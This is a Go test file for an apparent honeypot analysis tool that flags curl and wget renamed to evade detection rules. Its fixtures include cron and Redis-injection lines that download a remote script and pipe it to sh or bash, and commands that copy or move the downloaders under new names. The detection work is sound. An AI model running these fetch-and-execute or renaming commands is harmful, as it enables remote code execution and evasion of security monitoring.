package main

import (
	"slices"
	"strings"
	"testing"
)

// curl and wget copied under another name (cd1, wd1) to slip past rules that
// watch for "curl … | sh": a deliberate evasion, kept as an IOC.
func TestRenamedDownloaders(t *testing.T) {
	cases := []struct {
		text string
		want []dlAlias
	}{
		{"*/1 * * * * root cd1 -fsSL http://203.0.113.5/b.sh | sh", []dlAlias{{"cd1", "curl"}}},
		{"*/2 * * * * root wd1 -q -O- http://203.0.113.5/b.sh | sh", []dlAlias{{"wd1", "wget"}}},
		{"(wd1 -qO- http://x.example/a||cd1 -fsSL http://x.example/a)|bash", []dlAlias{{"wd1", "wget"}, {"cd1", "curl"}}},
		{"cp /usr/bin/curl /usr/bin/cd1; mv `which wget` /tmp/.w", []dlAlias{{"cd1", "curl"}, {".w", "wget"}}},
		{"curl -fsSL http://x.example/a | sh", nil},
		{"wget -qO- http://x.example/a | sh", nil},
		{"pip install -U https://x.example/p.tar.gz", nil},
		{"git clone https://x.example/r.git", nil},
		{"busybox wget -O- http://x.example/a", nil},
	}
	for _, c := range cases {
		if got := renamedDownloaders(c.text); !slices.Equal(got, c.want) {
			t.Errorf("%q: want %v, got %v", c.text, c.want, got)
		}
	}
}

// A Redis cron payload with a renamed curl: profile IOC, family link,
// timeline beat, and the report's downloads list.
func TestRedisRenamedDownloaderIsAnIOC(t *testing.T) {
	b := testBrain(t)
	b.onLure(lureLine("198.51.100.8", "redis", "payload", "\n\n*/1 * * * * root cd1 -fsSL http://203.0.113.5/b.sh | sh\n\n"))
	p := b.S.Profiles["198.51.100.8"]
	if p == nil || !slices.Contains(p.Downloaders, "cd1 (renamed curl)") {
		t.Fatalf("profile: %+v", p)
	}
	if !slices.Contains(familyKeys(p), "dlalias:cd1") {
		t.Fatalf("family keys: %v", familyKeys(p))
	}
	beat := false
	for _, x := range p.Timeline {
		beat = beat || strings.Contains(x.Msg, "renamed curl (cd1)")
	}
	if !beat {
		t.Fatal("no timeline beat")
	}
	if d := b.dossier("198.51.100.8"); !slices.Contains(d["downloaders"].([]string), "cd1 (renamed curl)") {
		t.Fatalf("dossier: %v", d["downloaders"])
	}
	sec := section(renderReport(b.wk, nil, Seen{}, nil, testMeta), "Payloads and downloads")
	if !strings.Contains(sec, "Renamed downloaders") || !strings.Contains(sec, "| `cd1 (renamed curl)` | 1 |") {
		t.Fatalf("report:\n%s", sec)
	}
}
